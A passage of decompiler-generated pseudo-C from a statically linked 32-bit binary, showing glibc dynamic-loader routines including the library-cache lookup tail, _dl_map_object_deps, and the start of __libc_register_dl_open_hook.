      if ((byte)(cVar4 - 0x30U) < 10) break;
      if ((byte)(cVar5 - 0x30U) < 10) goto LAB_080eb0d3;
      if (cVar5 != cVar4) {
        iVar7 = (int)cVar4 - (int)cVar5;
        goto LAB_080eb060;
      }
      pcVar10 = pcVar10 + 1;
      local_64 = local_64 + 1;
      cVar5 = *local_64;
      cVar4 = *pcVar10;
    }
    if (9 < (byte)(cVar5 - 0x30U)) goto LAB_080eb0d3;
    iVar7 = cVar4 + -0x30;
    pcVar10 = pcVar10 + 1;
    iVar1 = cVar5 + -0x30;
    cVar4 = *pcVar10;
    while ((byte)(cVar4 - 0x30U) < 10) {
      iVar7 = cVar4 + -0x30 + iVar7 * 10;
      pcVar10 = pcVar10 + 1;
      cVar4 = *pcVar10;
    }
    while( true ) {
      local_64 = local_64 + 1;
      cVar5 = *local_64;
      if (9 < (byte)(cVar5 - 0x30U)) break;
      iVar1 = cVar5 + -0x30 + iVar1 * 10;
    }
  } while (iVar7 == iVar1);
  iVar7 = iVar7 - iVar1;
LAB_080eb060:
  if (iVar7 != 0) goto LAB_080eb0d3;
  if (local_28 < 1) goto LAB_080eb5ea;
  local_64 = *(char **)(local_40 + 4);
  local_40 = local_40 + -0x18;
  if (local_ac <= local_64) goto LAB_080eb5ea;
  local_80 = local_28;
  local_28 = local_28 + -1;
  goto LAB_080eafdf;
LAB_080eb5ea:
  local_80 = local_28;
LAB_080eb0d3:
  local_44 = local_80 * 0x18;
  local_74 = (char *)0x0;
  do {
    piVar3 = (int *)(pcVar9 + local_44 + 0x30);
    if (local_24 < local_80) {
      if (local_ac <= (char *)piVar3[1]) break;
      local_5c = pcVar9 + piVar3[1];
      cVar5 = *local_5c;
      cVar4 = *param_1;
      pcVar10 = param_1;
      do {
        while( true ) {
          if (cVar4 == '\0') {
            iVar7 = -(int)cVar5;
            goto LAB_080eb1e1;
          }
          if ((byte)(cVar4 - 0x30U) < 10) break;
          if ((byte)(cVar5 - 0x30U) < 10) goto LAB_080eab7f;
          if (cVar5 != cVar4) {
            iVar7 = (int)cVar4 - (int)cVar5;
            goto LAB_080eb1e1;
          }
          pcVar10 = pcVar10 + 1;
          local_5c = local_5c + 1;
          cVar5 = *local_5c;
          cVar4 = *pcVar10;
        }
        if (9 < (byte)(cVar5 - 0x30U)) goto LAB_080eab7f;
        iVar7 = cVar4 + -0x30;
        pcVar10 = pcVar10 + 1;
        iVar1 = cVar5 + -0x30;
        cVar4 = *pcVar10;
        while ((byte)(cVar4 - 0x30U) < 10) {
          iVar7 = cVar4 + -0x30 + iVar7 * 10;
          pcVar10 = pcVar10 + 1;
          cVar4 = *pcVar10;
        }
        while( true ) {
          local_5c = local_5c + 1;
          cVar5 = *local_5c;
          if (9 < (byte)(cVar5 - 0x30U)) break;
          iVar1 = cVar5 + -0x30 + iVar1 * 10;
        }
      } while (iVar1 == iVar7);
      iVar7 = iVar7 - iVar1;
LAB_080eb1e1:
      if (iVar7 != 0) break;
    }
    iVar7 = *piVar3;
    if ((((iVar7 == 1) || (iVar7 == 3)) &&
        (((char *)piVar3[2] < local_ac &&
         ((local_74 == (char *)0x0 || (iVar7 == _dl_correct_cache_id)))))) &&
       ((_dl_osversion == 0 || ((uint)piVar3[3] <= _dl_osversion)))) {
      if ((local_70 & local_6c) == 0xffffffff) {
        local_b4 = piVar3[4];
        local_b0 = piVar3[5];
      }
      else {
        local_b4 = piVar3[4];
        local_b0 = piVar3[5];
        if (((local_b0 & 0xf0000) != 0) && (local_6c != (local_b0 & 0xf0000) || local_70 != 0))
        goto LAB_080eb1f8;
      }
      if (((local_b0 & ~(DAT_0813a894 | 0x800f0000)) == 0 && (local_b4 & ~_dl_hwcap) == 0) &&
         (local_74 = pcVar9 + piVar3[2], iVar7 == _dl_correct_cache_id)) break;
    }
LAB_080eb1f8:
    local_80 = local_80 + 1;
    local_44 = local_44 + 0x18;
  } while (local_80 <= local_18);
LAB_080eab7f:
  if ((((byte)_dl_debug_mask & 1) != 0) && (local_74 != (char *)0x0)) {
    _dl_debug_printf("  trying file=%s\n",local_74);
  }
  return local_74;
}

// ---- _dl_map_object_deps @ 080edd68 ----
void __regparm3
_dl_map_object_deps(int param_1,int param_2,int param_3,int param_4,undefined4 param_5)

{
  byte *pbVar1;
  char cVar2;
  int iVar3;
  int *piVar4;
  char *pcVar5;
  void *pvVar6;
  uint uVar7;
  char *pcVar8;
  uint uVar9;
  int *piVar10;
  int iVar11;
  uint uVar12;
  char *pcVar13;
  int iVar14;
  undefined1 *puVar15;
  undefined1 *puVar16;
  undefined1 *puVar17;
  undefined1 *puVar18;
  undefined4 *puVar19;
  int *piVar20;
  undefined4 *puVar21;
  int in_GS_OFFSET;
  undefined4 *local_a0;
  int local_9c;
  uint local_98;
  undefined4 local_94;
  int local_90;
  int local_8c;
  uint local_88;
  uint local_84;
  int local_80;
  int *local_7c;
  int *local_78;
  int local_74;
  int local_70;
  int local_6c;
  int local_68;
  int *local_64;
  int local_60;
  int local_5c;
  int *local_58;
  int *local_54;
  int local_50;
  int local_4c;
  int *local_48;
  int *local_44;
  int local_40;
  int *local_3c;
  uint local_38;
  uint local_34;
  int local_30;
  int local_2c;
  undefined4 local_28;
  int local_24;
  char *local_20;
  int local_1c;
  char *local_14;
  
  local_8c = param_1;
  local_90 = param_2;
  iVar11 = -(param_3 * 0xc + 0x28);
  local_94 = (int *)((int)&local_94 + iVar11 + 3 & 0xfffffff0);
  local_44 = local_94;
  *local_94 = 0;
  local_94[1] = param_1;
  piVar4 = local_94 + 3;
  local_94[2] = (int)piVar4;
  *(byte *)(param_1 + 0x17c) = *(byte *)(param_1 + 0x17c) & 0x9f | 0x20;
  if (param_3 == 0) {
    local_6c = 1;
    iVar3 = 0xc;
  }
  else {
    piVar20 = local_94 + 6;
    iVar3 = 0;
    do {
      iVar14 = *(int *)(param_2 + iVar3 * 4);
      *piVar4 = 0;
      piVar4[1] = iVar14;
      piVar4[2] = (int)piVar20;
      *(byte *)(iVar14 + 0x17c) = *(byte *)(iVar14 + 0x17c) & 0x9f | 0x20;
      iVar3 = iVar3 + 1;
      piVar4 = piVar4 + 3;
      piVar20 = piVar20 + 3;
    } while (param_3 != iVar3);
    local_6c = param_3 + 1;
    iVar3 = (param_3 + 1) * 0xc;
  }
  local_78 = (int *)((int)local_94 + iVar3 + -0xc);
  local_78[2] = 0;
  local_74 = *(int *)(in_GS_OFFSET + -0x18);
  local_14 = (char *)0x0;
  *(undefined4 *)(in_GS_OFFSET + -0x18) = 0;
  local_7c = local_94;
  local_68 = local_94[1];
  *local_94 = 1;
  puVar16 = (undefined1 *)((int)&local_a0 + iVar11);
  puVar15 = (undefined1 *)((int)&local_a0 + iVar11);
  if (*(int *)(local_68 + 0x158) == 0) goto LAB_080edf2c;
LAB_080ede2d:
  local_64 = (int *)0x0;
  do {
    if (((*(int *)(local_68 + 0x24) == 0) && (*(int *)(local_68 + 0xf0) == 0)) &&
       (*(int *)(local_68 + 0xe8) == 0)) {
LAB_080ede6f:
      local_60 = 0;
    }
    else {
      local_5c = *(int *)(*(int *)(local_68 + 0x34) + 4);
      local_24 = local_5c;
      local_30 = local_68;
      local_2c = param_4;
      local_28 = param_5;
      local_54 = *(int **)(local_68 + 8);
      iVar11 = *local_54;
      if (iVar11 == 0) goto LAB_080ede6f;
      local_48 = local_54 + 2;
      local_58 = local_7c;
      local_60 = 0;
      puVar15 = puVar16;
      do {
        puVar17 = puVar15;
        if (iVar11 == 1) {
          pcVar13 = (char *)(local_5c + local_54[1]);
          *(undefined4 *)(puVar15 + -4) = 0x24;
          *(char **)(puVar15 + -8) = pcVar13;
          *(undefined4 *)(puVar15 + -0xc) = 0x80edfa1;
          pcVar5 = strchr(*(char **)(puVar15 + -8),*(int *)(puVar15 + -4));
          pcVar8 = pcVar13;
          if (pcVar5 != (char *)0x0) {
            *(undefined4 *)(puVar15 + -4) = 0;
            *(char **)(puVar15 + -8) = pcVar5;
            *(undefined4 *)(puVar15 + -0xc) = 0x80ee504;
            iVar11 = _dl_dst_count();
            if (iVar11 != 0) {
              if (__libc_enable_secure != 0) {
                *(char **)(puVar15 + -4) = "DST not allowed in SUID/SGID programs";
                *(undefined4 *)(puVar15 + -8) = 0x80ee685;
                _dl_signal_error();
              }
              uVar12 = 0xffffffff;
              do {
                if (uVar12 == 0) break;
                uVar12 = uVar12 - 1;
                cVar2 = *pcVar8;
                pcVar8 = pcVar8 + 1;
              } while (cVar2 != '\0');
              iVar11 = ~uVar12 - 1;
              if (pcVar13 != (char *)0x0) {
                pcVar8 = *(char **)(local_68 + 0x198);
                if (pcVar8 == (char *)0x0) {
                  *(undefined4 *)(puVar15 + -4) = 0x80eea2a;
                  pcVar8 = (char *)_dl_get_origin();
                  *(char **)(local_68 + 0x198) = pcVar8;
                  if ((char *)0xfffffffd < pcVar8 + -1) goto LAB_080ee654;
                  uVar12 = 0xffffffff;
                  do {
                    if (uVar12 == 0) break;
                    uVar12 = uVar12 - 1;
                    cVar2 = *pcVar8;
                    pcVar8 = pcVar8 + 1;
                  } while (cVar2 != '\0');
                  uVar12 = ~uVar12 - 1;
                }
                else if (pcVar8 == (char *)0xffffffff) {
LAB_080ee654:
                  uVar12 = 0;
                }
                else {
                  uVar12 = 0xffffffff;
                  do {
                    if (uVar12 == 0) break;
                    uVar12 = uVar12 - 1;
                    cVar2 = *pcVar8;
                    pcVar8 = pcVar8 + 1;
                  } while (cVar2 != '\0');
                  uVar12 = ~uVar12 - 1;
                }
                if (uVar12 < _dl_platformlen) {
                  uVar12 = _dl_platformlen;
                }
                iVar11 = iVar11 + (uVar12 - 7) * (int)pcVar13;
              }
              iVar11 = -(iVar11 + 0x12U & 0xfffffffc);
              *(undefined4 *)(puVar15 + iVar11 + -4) = 0;
              *(uint *)(puVar15 + iVar11 + -8) = (uint)(puVar15 + iVar11 + 0xf) & 0xfffffff0;
              *(char **)(puVar15 + iVar11 + -0xc) = pcVar13;
              *(int *)(puVar15 + iVar11 + -0x10) = local_68;
              *(undefined4 *)(puVar15 + iVar11 + -0x14) = 0x80ee58c;
              pcVar8 = (char *)_dl_dst_substitute();
              puVar17 = puVar15 + iVar11;
              if (*pcVar8 == '\0') {
                puVar16 = puVar15 + iVar11;
                if (((byte)_dl_debug_mask & 1) != 0) {
                  *(char **)(puVar15 + iVar11 + -4) = pcVar13;
                  *(char **)(puVar15 + iVar11 + -8) =
                       "cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                  ;
                  *(undefined4 *)(puVar15 + iVar11 + -0xc) = 0x80ee5b2;
                  _dl_debug_printf();
                  puVar16 = puVar15 + iVar11;
                }
                goto LAB_080edff3;
              }
            }
          }
          puVar18 = puVar17 + -4;
          local_20 = pcVar8;
          *(int **)(puVar17 + -4) = &local_30;
          *(undefined4 *)(puVar17 + -8) = 0x80edfc4;
          local_70 = _dl_catch_error();
          if (local_14 != (char *)0x0) {
LAB_080ee5bc:
            puVar16 = puVar17 + -4;
            if (local_70 == 0) {
              local_70 = -1;
            }
            else {
              puVar16 = puVar17 + -4;
            }
            goto LAB_080ee1aa;
          }
          if ((*(byte *)(local_1c + 0x17c) & 0x60) == 0) {
            puVar18 = puVar17 + -0x20;
            piVar4 = (int *)((uint)(puVar17 + -0x11) & 0xfffffff0);
            piVar4[1] = local_1c;
            *piVar4 = 0;
            piVar4[2] = 0;
            local_78[2] = (int)piVar4;
            local_6c = local_6c + 1;
            *(byte *)(local_1c + 0x17c) = *(byte *)(local_1c + 0x17c) & 0x9f | 0x20;
            local_78 = piVar4;
          }
          puVar16 = puVar18;
          if (local_64 != (int *)0x0) {
            local_64[local_60] = local_1c;
            local_60 = local_60 + 1;
          }
        }
        else if ((iVar11 == 0x7ffffffd) || (puVar16 = puVar15, iVar11 == 0x7fffffff)) {
          pcVar13 = (char *)(local_5c + local_54[1]);
          *(undefined4 *)(puVar15 + -4) = 0x24;
          *(char **)(puVar15 + -8) = pcVar13;
          *(undefined4 *)(puVar15 + -0xc) = 0x80ee02e;
          pcVar5 = strchr(*(char **)(puVar15 + -8),*(int *)(puVar15 + -4));
          pcVar8 = pcVar13;
          if (pcVar5 != (char *)0x0) {
            *(undefined4 *)(puVar15 + -4) = 0;
            *(char **)(puVar15 + -8) = pcVar5;
            *(undefined4 *)(puVar15 + -0xc) = 0x80ee90f;
            iVar11 = _dl_dst_count();
            if (iVar11 != 0) {
              if (__libc_enable_secure != 0) {
                *(char **)(puVar15 + -4) = "DST not allowed in SUID/SGID programs";
                *(undefined4 *)(puVar15 + -8) = 0x80ee9e0;
                _dl_signal_error();
              }
              uVar12 = 0xffffffff;
              do {
                if (uVar12 == 0) break;
                uVar12 = uVar12 - 1;
                cVar2 = *pcVar8;
                pcVar8 = pcVar8 + 1;
              } while (cVar2 != '\0');
              iVar11 = ~uVar12 - 1;
              if (iVar11 != 0) {
                pcVar8 = *(char **)(local_68 + 0x198);
                if (pcVar8 == (char *)0x0) {
                  *(undefined4 *)(puVar15 + -4) = 0x80ee9fc;
                  pcVar8 = (char *)_dl_get_origin();
                  *(char **)(local_68 + 0x198) = pcVar8;
                  if ((char *)0xfffffffd < pcVar8 + -1) goto LAB_080ee9f0;
                  uVar12 = 0xffffffff;
                  do {
                    if (uVar12 == 0) break;
                    uVar12 = uVar12 - 1;
                    cVar2 = *pcVar8;
                    pcVar8 = pcVar8 + 1;
                  } while (cVar2 != '\0');
                  uVar12 = ~uVar12 - 1;
                }
                else if (pcVar8 == (char *)0xffffffff) {
LAB_080ee9f0:
                  uVar12 = 0;
                }
                else {
                  uVar12 = 0xffffffff;
                  do {
                    if (uVar12 == 0) break;
                    uVar12 = uVar12 - 1;
                    cVar2 = *pcVar8;
                    pcVar8 = pcVar8 + 1;
                  } while (cVar2 != '\0');
                  uVar12 = ~uVar12 - 1;
                }
                if (uVar12 < _dl_platformlen) {
                  uVar12 = _dl_platformlen;
                }
                iVar11 = iVar11 + (uVar12 - 7) * iVar11;
              }
              iVar11 = -(iVar11 + 0x12U & 0xfffffffc);
              *(undefined4 *)(puVar15 + iVar11 + -4) = 0;
              *(uint *)(puVar15 + iVar11 + -8) = (uint)(puVar15 + iVar11 + 0xf) & 0xfffffff0;
              *(char **)(puVar15 + iVar11 + -0xc) = pcVar13;
              *(int *)(puVar15 + iVar11 + -0x10) = local_68;
              *(undefined4 *)(puVar15 + iVar11 + -0x14) = 0x80ee998;
              pcVar8 = (char *)_dl_dst_substitute();
              puVar17 = puVar15 + iVar11;
              if (*pcVar8 == '\0') {
                if (*local_54 == 0x7ffffffd) {
                  *(char **)(puVar15 + iVar11 + -4) = "empty dynamics string token substitution";
                  *(undefined4 *)(puVar15 + iVar11 + -8) = 0x80ee9f0;
                  _dl_signal_error();
                }
                puVar16 = puVar15 + iVar11;
                if (((byte)_dl_debug_mask & 1) != 0) {
                  *(char **)(puVar15 + iVar11 + -4) = pcVar13;
                  *(char **)(puVar15 + iVar11 + -8) =
                       "cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                  ;
                  *(undefined4 *)(puVar15 + iVar11 + -0xc) = 0x80ee9c9;
                  _dl_debug_printf();
                  puVar16 = puVar15 + iVar11;
                }
                goto LAB_080edff3;
              }
            }
          }
          local_20 = pcVar8;
          if (*local_54 == 0x7ffffffd) {
            if (((byte)_dl_debug_mask & 1) != 0) {
              pcVar5 = *(char **)(local_68 + 4);
              if (*pcVar5 == '\0') {
                pcVar5 = *(char **)_dl_argv;
              }
              *(char **)(puVar17 + -4) = pcVar5;
              *(char **)(puVar17 + -8) = pcVar8;
              *(char **)(puVar17 + -0xc) = "load auxiliary object=%s requested by file=%s\n";
              *(undefined4 *)(puVar17 + -0x10) = 0x80ee8b8;
              _dl_debug_printf();
            }
            *(int **)(puVar17 + -4) = &local_30;
            *(undefined4 *)(puVar17 + -8) = 0x80ee631;
            _dl_catch_error();
            if (local_14 != (char *)0x0) {
              puVar16 = puVar17 + -4;
              if (local_14 != "out of memory") {
                *(char **)(puVar17 + -8) = local_14;
                *(undefined4 *)(puVar17 + -0xc) = 0x80ee64d;
                free(*(void **)(puVar17 + -8));
                puVar16 = puVar17 + -4;
              }
              goto LAB_080edff3;
            }
          }
          else {
            if (((byte)_dl_debug_mask & 1) != 0) {
              pcVar5 = *(char **)(local_68 + 4);
              if (*pcVar5 == '\0') {
                pcVar5 = *(char **)_dl_argv;
              }
              *(char **)(puVar17 + -4) = pcVar5;
              *(char **)(puVar17 + -8) = pcVar8;
              *(char **)(puVar17 + -0xc) = "load filtered object=%s requested by file=%s\n";
              *(undefined4 *)(puVar17 + -0x10) = 0x80ee8ff;
              _dl_debug_printf();
            }
            *(int **)(puVar17 + -4) = &local_30;
            *(undefined4 *)(puVar17 + -8) = 0x80ee06d;
            local_70 = _dl_catch_error();
            if (local_14 != (char *)0x0) goto LAB_080ee5bc;
          }
          piVar4 = (int *)((uint)(puVar17 + -0x11) & 0xfffffff0);
          *piVar4 = *local_58;
          piVar4[1] = local_58[1];
          piVar4[2] = local_58[2];
          *local_58 = 0;
          local_58[1] = local_1c;
          if (local_64 != (int *)0x0) {
            local_64[local_60] = local_1c;
            local_60 = local_60 + 1;
          }
          piVar20 = piVar4;
          if ((*(byte *)(local_1c + 0x17c) & 0x60) == 0) {
            local_58[2] = (int)piVar4;
            local_6c = local_6c + 1;
            *(byte *)(local_1c + 0x17c) = *(byte *)(local_1c + 0x17c) & 0x9f | 0x20;
            iVar11 = *(int *)(local_1c + 0x10);
          }
          else {
            do {
              piVar10 = piVar20;
              piVar20 = (int *)piVar10[2];
              if (piVar20 == (int *)0x0) {
                *local_58 = *piVar4;
                local_58[1] = piVar4[1];
                local_58[2] = piVar4[2];
                puVar16 = puVar17 + -0x20;
                goto LAB_080edff3;
              }
            } while (local_1c != piVar20[1]);
            local_58[2] = (int)piVar4;
            if (local_78 == (int *)piVar10[2]) {
              local_78 = piVar10;
            }
            piVar10[2] = ((int *)piVar10[2])[2];
            iVar11 = *(int *)(local_1c + 0x10);
          }
          if (iVar11 != 0) {
            *(undefined4 *)(iVar11 + 0xc) = *(undefined4 *)(local_1c + 0xc);
          }
          if (*(int *)(local_1c + 0xc) != 0) {
            *(undefined4 *)(*(int *)(local_1c + 0xc) + 0x10) = *(undefined4 *)(local_1c + 0x10);
          }
          *(undefined4 *)(local_1c + 0x10) = *(undefined4 *)(piVar4[1] + 0x10);
          *(int *)(piVar4[1] + 0x10) = local_1c;
          if (*(int *)(local_1c + 0x10) != 0) {
            *(int *)(*(int *)(local_1c + 0x10) + 0xc) = local_1c;
          }
          *(int *)(local_1c + 0xc) = piVar4[1];
          if (local_78 == local_58) {
            local_78 = piVar4;
            local_58 = piVar4;
            puVar16 = puVar17 + -0x20;
          }
          else {
            local_58 = piVar4;
            puVar16 = puVar17 + -0x20;
          }
        }
LAB_080edff3:
        local_54 = local_54 + 2;
        iVar11 = *local_48;
        local_48 = local_48 + 2;
        puVar15 = puVar16;
      } while (iVar11 != 0);
    }
    iVar11 = local_60;
    if (local_64 != (int *)0x0) {
      local_64[local_60] = 0;
      uVar12 = local_60 + 1;
      *(uint *)(puVar16 + -4) = uVar12 * 8 + 4;
      *(undefined4 *)(puVar16 + -8) = 0x80ede9a;
      piVar4 = (int *)malloc(*(size_t *)(puVar16 + -4));
      *(int **)(local_68 + 0x1e0) = piVar4;
      if (piVar4 == (int *)0x0) {
        *(char **)(puVar16 + -4) = "cannot allocate dependency list";
        *(undefined4 *)(puVar16 + -8) = 0x80ee675;
        _dl_signal_error();
      }
      *piVar4 = local_68;
      piVar20 = local_64;
      for (uVar9 = uVar12 & 0x3fffffff; piVar4 = piVar4 + 1, uVar9 != 0; uVar9 = uVar9 - 1) {
        *piVar4 = *piVar20;
        piVar20 = piVar20 + 1;
      }
      puVar19 = *(undefined4 **)(local_68 + 0x1e0);
      puVar21 = *(undefined4 **)(local_68 + 0x1e0) + iVar11 + 2;
      for (uVar12 = uVar12 & 0x3fffffff; uVar12 != 0; uVar12 = uVar12 - 1) {
        *puVar21 = *puVar19;
        puVar19 = puVar19 + 1;
        puVar21 = puVar21 + 1;
      }
    }
    if (*local_7c != 0) {
      while( true ) {
        local_7c = (int *)local_7c[2];
        if (local_7c == (int *)0x0) break;
        if (*local_7c == 0) goto LAB_080edf0f;
      }
      local_70 = 0;
LAB_080ee1aa:
      if ((*(int *)(in_GS_OFFSET + -0x18) == 0) && (local_74 != 0)) {
        *(int *)(in_GS_OFFSET + -0x18) = local_74;
      }
      if ((*(int *)(local_8c + 0x1e0) != 0) && ((*(byte *)(local_8c + 0x17c) & 3) == 2)) {
        *(int *)(puVar16 + -4) = *(int *)(local_8c + 0x1e0);
        *(undefined4 *)(puVar16 + -8) = 0x80ee5ce;
        free(*(void **)(puVar16 + -4));
      }
      *(int *)(puVar16 + -4) = local_6c * 8 + 4;
      *(undefined4 *)(puVar16 + -8) = 0x80ee1f2;
      pvVar6 = malloc(*(size_t *)(puVar16 + -4));
      *(void **)(local_8c + 0x1e0) = pvVar6;
      if (pvVar6 == (void *)0x0) {
        *(char **)(puVar16 + -4) = "cannot allocate symbol search list";
        *(undefined4 *)(puVar16 + -8) = 0x80ee6d4;
        _dl_signal_error();
      }
      *(int *)(local_8c + 0x158) = (int)pvVar6 + local_6c * 4 + 4;
      *(int *)(local_8c + 0x15c) = local_6c;
      if (param_4 == 0) {
        local_88 = 0;
        do {
          *(int *)(*(int *)(local_8c + 0x158) + local_88 * 4) = local_44[1];
          local_88 = local_88 + 1;
          *(byte *)(local_44[1] + 0x17c) = *(byte *)(local_44[1] + 0x17c) & 0x9f;
          piVar4 = local_44 + 2;
          local_44 = (int *)*piVar4;
        } while ((int *)*piVar4 != (int *)0x0);
      }
      else {
        local_88 = 0;
        do {
          iVar11 = local_44[1];
          if ((*(byte *)(iVar11 + 0x17d) & 2) == 0) {
            *(int *)(*(int *)(local_8c + 0x158) + local_88 * 4) = iVar11;
            local_88 = local_88 + 1;
            *(byte *)(local_44[1] + 0x17c) = *(byte *)(local_44[1] + 0x17c) & 0x9f;
            local_44 = (int *)local_44[2];
          }
          else {
            *(int *)(local_8c + 0x15c) = *(int *)(local_8c + 0x15c) + -1;
            *(byte *)(iVar11 + 0x17c) = *(byte *)(iVar11 + 0x17c) & 0x9f;
            local_44 = (int *)local_44[2];
          }
        } while (local_44 != (int *)0x0);
      }
      if ((_dl_debug_mask._1_1_ & 4) == 0) {
LAB_080ee2a5:
        local_a0 = *(undefined4 **)(local_8c + 0x158);
      }
      else if (local_8c == _dl_ns) {
        if (local_88 == 0) goto LAB_080ee2a5;
        local_38 = 0;
        local_a0 = *(undefined4 **)(local_8c + 0x158);
        do {
          iVar11 = local_a0[local_38];
          if ((local_8c != iVar11) &&
             ((*(int *)(iVar11 + 0x1c0) == 0 || (*(int *)(*(int *)(iVar11 + 0x1c0) + 4) == 0)))) {
            if ((*(int *)(iVar11 + 0xf0) != 0) || (*(int *)(iVar11 + 0xe8) != 0)) {
              *(char **)(puVar16 + -4) = "Filters not supported with LD_TRACE_PRELINKING";
              *(undefined4 *)(puVar16 + -8) = 0x80ee83e;
              _dl_signal_error();
            }
            local_3c = *(int **)(local_8c + 0x1e0);
            *local_3c = iVar11;
            piVar4 = local_3c + 1;
            *(byte *)(iVar11 + 0x17c) = *(byte *)(iVar11 + 0x17c) & 0x9f | 0x20;
            iVar3 = *(int *)(iVar11 + 0x1e0);
            if (iVar3 != 0) {
              iVar14 = *(int *)(iVar3 + 4);
              while (iVar14 != 0) {
                if ((*(byte *)(iVar14 + 0x17c) & 0x60) == 0) {
                  *(undefined4 *)(puVar16 + -4) = 0x80ee79e;
                  iVar14 = _dl_build_local_scope();
                  piVar4 = piVar4 + iVar14;
                }
                iVar14 = *(int *)(iVar3 + 8);
                iVar3 = iVar3 + 4;
              }
            }
            uVar12 = (int)piVar4 - (int)local_3c >> 2;
            if (uVar12 != 0) {
              uVar9 = 0;
              do {
                pbVar1 = (byte *)(*(int *)(*(int *)(local_8c + 0x1e0) + uVar9 * 4) + 0x17c);
                *pbVar1 = *pbVar1 & 0x9f;
                uVar9 = uVar9 + 1;
              } while (uVar9 < uVar12);
            }
            local_84 = uVar12 * 4;
            *(uint *)(puVar16 + -4) = uVar12 * 4 + 8;
            *(undefined4 *)(puVar16 + -8) = 0x80ee7db;
            piVar4 = (int *)malloc(*(size_t *)(puVar16 + -4));
            *(int **)(iVar11 + 0x1c0) = piVar4;
            if (piVar4 == (int *)0x0) {
              *(char **)(puVar16 + -4) = "cannot allocate symbol search list";
              *(undefined4 *)(puVar16 + -8) = 0x80ee89a;
              _dl_signal_error();
            }
            piVar4[1] = uVar12;
            *piVar4 = (int)(piVar4 + 2);
            piVar20 = *(int **)(local_8c + 0x1e0);
            piVar4 = piVar4 + 2;
            for (uVar12 = local_84 >> 2; uVar12 != 0; uVar12 = uVar12 - 1) {
              *piVar4 = *piVar20;
              piVar20 = piVar20 + 1;
              piVar4 = piVar4 + 1;
            }
            local_a0 = *(undefined4 **)(local_8c + 0x158);
          }
          local_38 = local_38 + 1;
        } while (local_38 != local_88);
      }
      else {
        local_a0 = *(undefined4 **)(local_8c + 0x158);
      }
      uVar12 = *(uint *)(local_8c + 0x1e8);
      if (uVar12 != 0) {
        uVar9 = 0;
        do {
          if (1 < local_88) {
            local_9c = *(int *)(local_8c + 0x1ec);
            iVar11 = *(int *)(local_9c + uVar9 * 4);
            if (iVar11 != local_a0[1]) {
              uVar7 = 1;
              do {
                uVar7 = uVar7 + 1;
                if (uVar7 == local_88) goto LAB_080ee341;
              } while (iVar11 != local_a0[uVar7]);
            }
            uVar7 = uVar9 + 1;
            if (uVar7 < uVar12) {
              iVar11 = uVar7 * 4;
              do {
                ((undefined4 *)(iVar11 + local_9c))[-1] = *(undefined4 *)(iVar11 + local_9c);
                uVar7 = uVar7 + 1;
                iVar11 = iVar11 + 4;
              } while (uVar7 < uVar12);
            }
            uVar12 = uVar12 - 1;
            *(uint *)(local_8c + 0x1e8) = uVar12;
            uVar9 = uVar9 - 1;
          }
LAB_080ee341:
          uVar9 = uVar9 + 1;
        } while (uVar9 < uVar12);
      }
      local_40 = local_88 << 2;
      puVar19 = local_a0;
      puVar21 = *(undefined4 **)(local_8c + 0x1e0);
      for (uVar12 = local_88 & 0x3fffffff; uVar12 != 0; uVar12 = uVar12 - 1) {
        *puVar21 = *puVar19;
        puVar19 = puVar19 + 1;
        puVar21 = puVar21 + 1;
      }
      if (local_88 < 2) {
        iVar11 = *(int *)(local_8c + 0x1e0);
      }
      else {
        local_34 = 1;
        iVar11 = *(int *)(local_8c + 0x1e0);
        do {
          iVar3 = *(int *)(*(int *)(local_8c + 0x158) + local_34 * 4);
          if (iVar3 == *(int *)(iVar11 + 4)) {
            local_50 = 1;
            uVar12 = 2;
          }
          else {
            local_50 = 1;
            do {
              iVar14 = local_50;
              local_50 = local_50 + 1;
            } while (iVar3 != *(int *)(iVar11 + local_50 * 4));
            uVar12 = iVar14 + 2;
          }
          if (uVar12 < local_88) {
            local_4c = uVar12 * 4;
            local_98 = local_88;
            do {
              local_80 = *(int *)(iVar11 + local_4c);
              piVar4 = *(int **)(*(int *)(iVar11 + local_4c) + 0x1e0);
              if (piVar4 != (int *)0x0) {
                do {
                  iVar14 = *piVar4;
                  if (iVar14 == 0) goto LAB_080ee3f5;
                  piVar4 = piVar4 + 1;
                } while (iVar3 != iVar14);
                iVar14 = local_50 * 4;
                iVar11 = iVar11 + iVar14;
                *(uint *)(puVar16 + -4) = (uVar12 - local_50) * 4;
                *(int *)(puVar16 + -8) = iVar11;
                *(int *)(puVar16 + -0xc) = iVar11 + 4;
                *(undefined4 *)(puVar16 + -0x10) = 0x80ee454;
                memmove(*(void **)(puVar16 + -0xc),*(void **)(puVar16 + -8),
                        *(size_t *)(puVar16 + -4));
                iVar11 = *(int *)(local_8c + 0x1e0);
                *(int *)(iVar14 + iVar11) = local_80;
                local_50 = local_50 + 1;
              }
LAB_080ee3f5:
              uVar12 = uVar12 + 1;
              local_4c = local_4c + 4;
            } while (local_98 != uVar12);
          }
          local_34 = local_34 + 1;
        } while (local_34 != local_88);
      }
      *(undefined4 *)(iVar11 + local_40) = 0;
      if (local_70 == 0) {
        return;
      }
      if (local_70 == -1) {
        local_70 = 0;
      }
      *(char **)(puVar16 + -4) = local_14;
      *(undefined4 *)(puVar16 + -8) = 0x80ee6a3;
      _dl_signal_error();
    }
LAB_080edf0f:
    local_68 = local_7c[1];
    *local_7c = 1;
    puVar15 = puVar16;
    if (*(int *)(local_68 + 0x158) != 0) goto LAB_080ede2d;
LAB_080edf2c:
    puVar16 = puVar15;
    if (((*(int *)(local_68 + 0x1e0) != 0) || (local_8c == local_68)) ||
       (*(ushort *)(local_68 + 0x156) == 0)) goto LAB_080ede2d;
    iVar11 = -((uint)*(ushort *)(local_68 + 0x156) * 4 + 0x12 & 0xffffc);
    puVar16 = puVar15 + iVar11;
    local_64 = (int *)((uint)(puVar15 + iVar11 + 0xf) & 0xfffffff0);
  } while( true );
}

// ---- __libc_register_dl_open_hook @ 080f03c4 ----

char * __libc_register_dl_open_hook(undefined4 param_1)

{
  int iVar1;
  undefined4 local_1c;
  char *local_18;
  int *local_14;
  char *local_10;
  char *local_c;
  
  local_1c = param_1;
  local_18 = "_dl_open_hook";
  local_c = (char *)0x0;
  _dl_catch_error(&local_1c);
  if (local_c == (char *)0x0) {
    if (local_14 == (int *)0x0) {
      iVar1 = 0;
    }
    else {
      iVar1 = *local_14;
    }
    local_c = local_10;
    if ((undefined4 *)(iVar1 + *(int *)(local_10 + 4)) != (undefined4 *)0x0) {
      *(undefined4 *)(iVar1 + *(int *)(local_10 + 4)) = _dl_open_hook;
      return local_10;
    }
  }
